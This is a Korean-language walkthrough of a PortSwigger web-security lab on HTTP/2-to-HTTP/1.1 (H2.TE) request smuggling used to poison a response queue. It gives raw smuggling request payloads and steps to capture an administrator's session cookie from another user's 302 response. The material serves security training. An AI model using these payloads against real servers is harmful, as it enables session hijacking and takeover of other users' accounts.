# H2.TE 요청 스머글링을 통한 응답 큐 오염

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/advanced/response-queue-poisoning/lab-request-smuggling-h2-response-queue-poisoning-via-te-request-smuggling)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

H2.TE로 응답 큐를 오염시킨다.

## 풀이

HTTP/2 요청을 HTTP/1.1로 다운그레이드하는 프런트엔드를 노린다. H2 요청 본문에 chunked로 완전한 요청 하나를 밀반입해 응답 큐를 오염시키고, 관리자의 로그인 후 세션 쿠키가 담긴 302 응답을 가로챈다.

1. 먼저 프리픽스 밀반입을 확인한다(프로토콜을 HTTP/2로 설정):

```
POST / HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Transfer-Encoding: chunked

0

SMUGGLED
```

두 번째 요청마다 404가 오면 백엔드가 밀반입 프리픽스에 다음 요청을 붙인 것이다.

2. 완전한 요청을 밀반입해 응답 큐를 오염시킨다(두 경로 모두 존재하지 않는 엔드포인트라 항상 404 → 남의 응답을 식별하기 쉬움):

```
POST /x HTTP/2
Host: YOUR-LAB-ID.web-security-academy.net
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net

```

> 밀반입 요청은 Host 뒤에 `\r\n\r\n`으로 정확히 끝내야 한다.

3. 보내서 큐를 오염시키면 내 404가 돌아온다. 약 5초 기다렸다가 다시 보내 임의 응답을 당겨온다. 302(관리자 로그인 후 세션 쿠키)가 잡힐 때까지 반복한다.
4. 탈취한 세션 쿠키로 관리자로 접속한다.

## 포인트

- H2→H1.1 다운그레이드 시 `Transfer-Encoding: chunked`가 재도입돼 TE 기반 밀반입이 성립.
- 응답 큐 오염: 큐에 밀반입 요청을 끼워 넣어 이후 사용자의 응답을 당겨온다. 404로 통일해 남의 응답을 구분.
